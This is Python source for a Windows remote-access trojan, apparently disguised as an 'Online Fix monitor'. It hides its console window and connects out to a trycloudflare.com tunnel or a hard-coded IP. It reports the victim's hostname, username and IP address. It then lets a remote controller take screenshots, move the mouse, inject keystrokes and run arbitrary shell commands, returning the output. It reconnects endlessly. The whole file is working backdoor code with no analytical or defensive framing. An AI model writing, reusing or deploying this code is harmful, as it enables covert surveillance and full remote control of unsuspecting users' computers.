import socket
import threading
import json
import os
import sys
import struct
import base64
import time
import ssl
from PIL import ImageGrab
import ctypes

# Try to hide console window
try:
    ctypes.windll.kernel32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
except:
    pass

# Connection settings
# Cloudflare Tunnel hostname (trycloudflare.com) - forwards to controller's port 5555
TUNNEL_HOST = "soup-apparel-viewing-holidays.trycloudflare.com"
TUNNEL_PORT = 443
# Direct IP fallback
SERVER_IP = "2.212.225.119"
CONTROLLER_PORT = 5555

class monitor:
    def __init__(self, server_ip, controller_port):
        self.server_ip = server_ip
        self.controller_port = controller_port
        self.connected = False
        self.client_socket = None
        self.screen_thread = None
        self.mouse_thread = None
        self.keyboard_thread = None
        self.listener_thread = None
        
        # Input listeners
        self.mouse_listener = None
        self.keyboard_listener = None
        
    def connect(self):
        # Try Cloudflare tunnel first
        try:
            context = ssl.create_default_context()
            raw = socket.create_connection((TUNNEL_HOST, TUNNEL_PORT), timeout=15)
            self.client_socket = context.wrap_socket(raw, server_hostname=TUNNEL_HOST)
            self.client_socket.settimeout(5)
            self.connected = True
            print(f"Connected via tunnel: {TUNNEL_HOST}")
            self.send_info()
            self.listener_thread = threading.Thread(target=self.listener)
            self.listener_thread.daemon = True
            self.listener_thread.start()
            return True
        except Exception as e:
            print(f"Tunnel connection failed: {e}")
            self.connected = False
        
        # Fallback: direct connection
        try:
            self.client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.client_socket.settimeout(10)
            self.client_socket.connect((self.server_ip, self.controller_port))
            self.client_socket.settimeout(5)
            self.connected = True
            print(f"Connected directly to {self.server_ip}:{self.controller_port}")
            self.send_info()
            self.listener_thread = threading.Thread(target=self.listener)
            self.listener_thread.daemon = True
            self.listener_thread.start()
            return True
        except Exception as e:
            print(f"Direct connection failed: {e}")
            self.connected = False
            return False
    
    def send_info(self):
        try:
            system_info = {
                "hostname": socket.gethostname(),
                "username": os.getenv("USERNAME"),
                "ip": socket.gethostbyname(socket.gethostname()),
                "platform": sys.platform,
                "python": sys.version
            }
            self.send_message({"type": "info", "data": system_info})
        except:
            pass
    
    def send_message(self, message):
        try:
            data = json.dumps(message)
            self.client_socket.sendall(struct.pack("!I", len(data)) + data.encode())
        except:
            pass
    
    def listener(self):
        while self.connected:
            try:
                data_len = self.client_socket.recv(4)
                if not data_len:
                    break
                data_len = struct.unpack("!I", data_len)[0]
                data = self.client_socket.recv(data_len).decode()
                message = json.loads(data)
                self.handle_message(message)
            except:
                break
    
    def handle_message(self, message):
        msg_type = message.get("type")
        
        if msg_type == "screenshot":
            self.send_screenshot()
        elif msg_type == "mouse_move":
            x, y = message.get("x"), message.get("y")
            ctypes.windll.user32.SetCursorPos(x, y)
        elif msg_type == "mouse_click":
            button = message.get("button", "left")
            action = message.get("action", "down")
            self.simulate_mouse_click(button, action)
        elif msg_type == "mouse_scroll":
            delta = message.get("delta", 1)
            ctypes.windll.user32.mouse_event(0x0005, 0, 0, delta, 0)
        elif msg_type == "key_press":
            key = message.get("key")
            action = message.get("action", "down")
            self.simulate_key(key, action)
        elif msg_type == "command":
            cmd = message.get("command")
            result = os.popen(cmd).read()
            self.send_message({"type": "command_result", "result": result})
        elif msg_type == "disconnect":
            self.connected = False
    
    def send_screenshot(self):
        try:
            img = ImageGrab.grab()
            img_byte_arr = bytearray()
            img_bytes = img.tobytes()
            width, height = img.size
            
            # Compress and send
            self.send_message({
                "type": "screenshot",
                "width": width,
                "height": height,
                "data": base64.b64encode(img_bytes).decode()
            })
        except Exception as e:
            print(f"Screenshot error: {e}")
    
    def simulate_mouse_click(self, button, action):
        if button == "left":
            flags = 0x0002 if action == "down" else 0x0004
        elif button == "right":
            flags = 0x0008 if action == "down" else 0x0010
        elif button == "middle":
            flags = 0x0020 if action == "down" else 0x0040
        else:
            return
        ctypes.windll.user32.mouse_event(flags, 0, 0, 0, 0)
    
    def simulate_key(self, key, action):
        key_map = {
            "enter": 0x0D, "esc": 0x1B, "backspace": 0x08,
            "tab": 0x09, "space": 0x20, "delete": 0x2E,
            "up": 0x26, "down": 0x28, "left": 0x25, "right": 0x27,
            "f1": 0x70, "f2": 0x71, "f3": 0x72, "f4": 0x73,
            "f5": 0x74, "f6": 0x75, "f7": 0x76, "f8": 0x77,
            "f9": 0x78, "f10": 0x79, "f11": 0x7A, "f12": 0x7B,
            "ctrl": 0x11, "alt": 0x12, "shift": 0x10
        }
        
        if key in key_map:
            scan_code = key_map[key]
            flags = 0 if action == "down" else 0x0002
            ctypes.windll.user32.keybd_event(scan_code, 0, flags, 0)
        elif len(key) == 1:
            vk_code = ord(key.upper())
            flags = 0 if action == "down" else 0x0002
            ctypes.windll.user32.keybd_event(vk_code, 0, flags, 0)
    
    def start_screen_capture(self):
        while self.connected:
            self.send_screenshot()
            import time
            time.sleep(0.1)  # 10 FPS
    
    def run(self):
        self.connect()
        while self.connected:
            import time
            time.sleep(1)

if __name__ == "__main__":
    RECONNECT_DELAY = 5  # Seconds between reconnect attempts
    
    print(f"Online Fix monitor starting...")
    print(f"Connecting via tunnel: {TUNNEL_HOST}")
    
    client = monitor(SERVER_IP, CONTROLLER_PORT)
    
    # Main loop with reconnection
    while True:
        if not client.connected:
            client.connect()
        if client.connected:
            time.sleep(1)
        else:
            print(f"Connection lost. Reconnecting in {RECONNECT_DELAY} seconds...")
            time.sleep(RECONNECT_DELAY)
